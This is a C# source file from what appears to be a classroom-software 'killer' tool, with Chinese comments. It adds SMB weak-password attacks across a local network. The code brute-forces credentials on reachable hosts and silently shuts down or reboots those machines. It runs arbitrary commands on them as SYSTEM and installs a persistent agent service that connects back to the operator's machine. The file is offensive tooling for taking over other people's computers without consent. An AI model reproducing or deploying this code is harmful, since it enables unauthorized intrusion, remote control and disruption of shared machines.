using JiYuKiller.Core.Agent;
using JiYuKiller.Core.Net;
using System.Diagnostics;

namespace JiYuKiller.App;

/// <summary>
/// 「最稳控制」页内逻辑：SMB 弱口令横向。
/// 为什么它最稳：不依赖极域版本、不依赖教师端是否在跑、不用往对方机器塞东西也能关机；
/// 一旦口令命中，还能直接把 agent 投进去变成永久可控（关机/命令/文件/屏幕/限速全有）。
/// </summary>
public partial class MainForm
{
    /// <summary>IP → 已命中的凭据。</summary>
    private readonly Dictionary<string, SmbPwn.Cred> _smbHits = new();

    private List<string> SmbTargets(bool all)
    {
        var sel = _hostList.SelectedItems.Count > 0
            ? _hostList.SelectedItems.Cast<ListViewItem>().Select(i => i.Text).ToList()
            : new List<string>();
        if (sel.Count > 0) return sel;
        if (all || _hosts.Count > 0) return _hosts.Keys.OrderBy(x => x, StringComparer.Ordinal).ToList();
        return new List<string>();
    }

    private async Task SmbScanAsync(bool all)
    {
        var targets = SmbTargets(all);
        if (targets.Count == 0) { Log("没有目标：先扫描网段，或在列表里选中几台"); return; }
        var cands = SmbPwn.CandidateCreds();
        Log($"== SMB 弱口令扫描：{targets.Count} 台 × {cands.Count} 个口令（先探 445/139，只对开着的试）==");

        await Task.Run(() =>
        {
            foreach (var ip in targets)
            {
                if (!SmbPwn.IsReachable(ip))
                {
                    Log($"[smb] {ip} 未开放 445/139，跳过（它可能只跑极域客户端）");
                    continue;
                }
                var hit = SmbPwn.TryAll(ip, cands, Log);
                if (hit != null)
                {
                    _smbHits[ip] = hit.Cred;
                    Ui(() =>
                    {
                        var it = _hostList.Items.Cast<ListViewItem>().FirstOrDefault(x => x.Text == ip);
                        if (it != null && it.SubItems.Count > 4) it.SubItems[4].Text = $"SMB:{hit.Cred}";
                        else if (it != null) it.SubItems.Add($"SMB:{hit.Cred}");
                    });
                    Log($"[smb] {ip} 可完全控制（凭据 {hit.Cred}）→ 可远程关机 / 执行命令 / 投放 Agent");
                }
            }
            Log($"== SMB 扫描结束：命中 {_smbHits.Count} 台 ==");
        });
    }

    private async Task SmbKillAsync()
    {
        var targets = _smbHits.Keys.ToList();
        if (targets.Count == 0)
        {
            var again = MessageBox.Show(this, "还没有命中凭据。要先对选中/全部主机做一次弱口令扫描吗？", "最稳控制",
                MessageBoxButtons.YesNo, MessageBoxIcon.Question);
            if (again != DialogResult.Yes) return;
            await SmbScanAsync(all: true);
            targets = _smbHits.Keys.ToList();
            if (targets.Count == 0) { Log("没有命中任何凭据，无法远程关机"); return; }
        }

        var reboot = MessageBox.Show(this, "是 = 重启，否 = 关机", "最稳控制", MessageBoxButtons.YesNo, MessageBoxIcon.Question) == DialogResult.Yes;
        Log($"== 远程{(reboot ? "重启" : "关机")} {targets.Count} 台（IPC$ 认证 + shutdown RPC，对方无弹窗）==");
        await Task.Run(() =>
        {
            foreach (var ip in targets)
            {
                var (ok, output) = SmbPwn.RemoteShutdown(ip, _smbHits[ip], reboot, 0);
                Log(ok ? $"[smb] {ip} 已下发{(reboot ? "重启" : "关机")}命令" : $"[smb] {ip} 失败：{Short(output)}");
            }
        });
    }

    private async Task SmbPushAgentAsync()
    {
        var targets = _smbHits.Keys.ToList();
        if (targets.Count == 0) { Log("先做一次 SMB 弱口令扫描，命中后才能投放"); return; }

        var agent = FindAgentExe();
        if (agent == null) { Log("没找到 agent.exe（应在程序目录的 agent\\agent.exe 或 agent.exe）"); return; }
        var controller = LanScanner.GetLocalIPv4s().FirstOrDefault()?.ToString() ?? "";
        if (controller.Length == 0) { Log("取不到本机 IP"); return; }
        int port = AgtProtocol.DefaultPort;
        Log($"== 投放 Agent：{agent} → {targets.Count} 台，回连 {controller}:{port}（sc 服务 + 开机自启）==");

        await Task.Run(() =>
        {
            foreach (var ip in targets)
            {
                var (ok, detail) = SmbPwn.PushAgent(ip, _smbHits[ip], agent, controller, port);
                Log(ok ? $"[smb] {ip} Agent 已注册为服务，约 5~10 秒后应出现在「⑩ 我的 Agent」列表"
                       : $"[smb] {ip} 投放失败：{Short(detail)}");
            }
        });
        Log("提示：切到「⑩ 我的 Agent」页并启动控制面，稍等被控端上线。");
    }

    private async Task SmbExecAsync()
    {
        var targets = _smbHits.Keys.ToList();
        if (targets.Count == 0) { Log("先做一次 SMB 弱口令扫描"); return; }
        var cmd = PromptText("远程执行命令", "在已命中凭据的主机上以 SYSTEM 执行（如 taskkill /f /im StudentMain.exe）：");
        if (string.IsNullOrWhiteSpace(cmd)) return;
        Log($"== 远程执行：{cmd} × {targets.Count} 台 ==");
        await Task.Run(() =>
        {
            foreach (var ip in targets)
            {
                var (ok, output) = SmbPwn.RemoteExec(ip, _smbHits[ip], cmd);
                Log(ok ? $"[smb] {ip} 已执行" : $"[smb] {ip} 失败：{Short(output)}");
            }
        });
    }

    private static string? FindAgentExe()
    {
        var baseDir = AppContext.BaseDirectory;
        var candidates = new[]
        {
            Path.Combine(baseDir, "agent.exe"),
            Path.Combine(baseDir, "agent", "agent.exe"),
            Path.Combine(baseDir, "..", "JiYuKiller.Agent", "agent.exe"),
            Path.Combine(baseDir, "..", "..", "JiYuKiller.Agent", "agent.exe"),
        };
        return candidates.Select(Path.GetFullPath).FirstOrDefault(File.Exists);
    }

    private static string Short(string s) => s.Length > 160 ? s[..160] + "…" : s.Replace("\r", " ").Replace("\n", " ");
}
